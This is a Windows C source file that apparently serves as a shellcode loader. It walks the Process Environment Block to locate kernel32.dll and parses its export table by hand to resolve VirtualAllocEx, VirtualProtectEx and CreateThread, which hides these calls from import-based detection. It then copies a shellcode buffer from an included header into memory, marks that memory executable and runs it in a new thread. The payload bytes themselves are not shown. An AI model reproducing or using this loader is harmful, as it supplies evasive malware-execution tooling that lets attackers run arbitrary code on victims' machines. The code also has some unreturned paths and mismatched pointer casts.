#include <stdio.h>
#include <Windows.h>
#include <winternl.h>
#include "bum.h"

BOOL IsStringEqual(IN LPCWSTR Str1, IN LPCWSTR Str2) {

	if (Str1 == NULL || Str2 == NULL)
		return FALSE;

	return CompareStringOrdinal(
		Str1, -1,
		Str2, -1,
		TRUE
	) == CSTR_EQUAL;
}

HMODULE CustomGetModuleHandle(IN LPCWSTR szModuleName) {
	PPEB pPeb = (PPEB)(__readgsqword(0x60));
	PPEB_LDR_DATA pLdr = (PPEB_LDR_DATA)(pPeb->Ldr);
	PLDR_DATA_TABLE_ENTRY pDte = (PLDR_DATA_TABLE_ENTRY)(pLdr->InMemoryOrderModuleList.Flink);

	while (pDte) {
		if (pDte->FullDllName.Length != NULL) {
			wprintf(L"[+] %s \n", pDte->FullDllName.Buffer);
			if (IsStringEqual(pDte->FullDllName.Buffer, szModuleName)) {
				wprintf(L"[+] Dll Found: %s at 0x%p \n", pDte->FullDllName.Buffer, pDte->Reserved2[0]);
				return (HMODULE)pDte->Reserved2[0];
			}
		}
		else {
			break;
		}
		pDte = *(PLDR_DATA_TABLE_ENTRY*)(pDte);
	}
}
FARPROC CustomGetProcAddress(IN HMODULE hModule, IN LPCSTR LpApiName) {

	PBYTE pBase = (PBYTE)hModule;

	PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)pBase;
	PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)(pBase + dosHeader->e_lfanew);
	IMAGE_OPTIONAL_HEADER optionHeader = ntHeaders->OptionalHeader;

	PIMAGE_EXPORT_DIRECTORY exportDirectory = (PIMAGE_EXPORT_DIRECTORY)(pBase + optionHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);
	printf("Number of Functions: %d", exportDirectory->NumberOfFunctions);


	PDWORD FunctionNameArray = (PDWORD)(pBase + exportDirectory->AddressOfNames);
	PDWORD FunctionAddrressArray = (PDWORD)(pBase + exportDirectory->AddressOfFunctions);
	PWORD FunctionNameOrdinalsArray = (PDWORD)(pBase + exportDirectory->AddressOfNameOrdinals);
	for (DWORD i = 0; i < exportDirectory->NumberOfFunctions; i++) {
		char* pFunctionName = (char*)(pBase + FunctionNameArray[i]);
		DWORD wFunctionOrdinal = FunctionNameOrdinalsArray[i];
		PVOID pFunctionAddress = (PVOID)(pBase + FunctionAddrressArray[wFunctionOrdinal]);
		//printf("[+] %s \n", pFunctionName);
		if (strcmp(LpApiName, pFunctionName) == 0) {
			printf("[%d] Name: %s | Ordinal: %d | Address: 0x%p \n", i, pFunctionName, wFunctionOrdinal, pFunctionAddress);
			return pFunctionAddress;
		}
	}
}

int main(int argc, char* argv[]) {
	myVirtualAllocEx pVirtualAllocEx = CustomGetProcAddress(CustomGetModuleHandle(L"kernel32.dll"), "VirtualAllocEx");
	myVirtualProtectEx pVirtualProtectEx = CustomGetProcAddress(CustomGetModuleHandle(L"kernel32.dll"), "VirtualProtectEx");
	myCreateThread pCreateThread = CustomGetProcAddress(CustomGetModuleHandle(L"kernel32.dll"), "CreateThread");


	printf("pVirtualAllocEx: 0x%p \n", pVirtualAllocEx);
	printf("pVirtualProtectEx: 0x%p \n", pVirtualProtectEx);
	printf("pCreateThread: 0x%p \n", pCreateThread);

	PBYTE pShellcode = (PBYTE)buf;
	SIZE_T sShellcode = sizeof(buf);

	DWORD* lpflOldProtect = { 0 };

	LPVOID memwrote = pVirtualAllocEx(GetCurrentProcess(), NULL, sShellcode, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
	printf("Wrote at 0x%p\n", memwrote);

	memcpy(memwrote, pShellcode, sShellcode);
	DWORD	dwOldProtection = NULL;
	pVirtualProtectEx(GetCurrentProcess(), memwrote, sShellcode, PAGE_EXECUTE_READWRITE, &dwOldProtection);

	pCreateThread(NULL, NULL, (LPTHREAD_START_ROUTINE)memwrote, NULL, NULL, NULL);

	getchar();
	return EXIT_SUCCESS;
}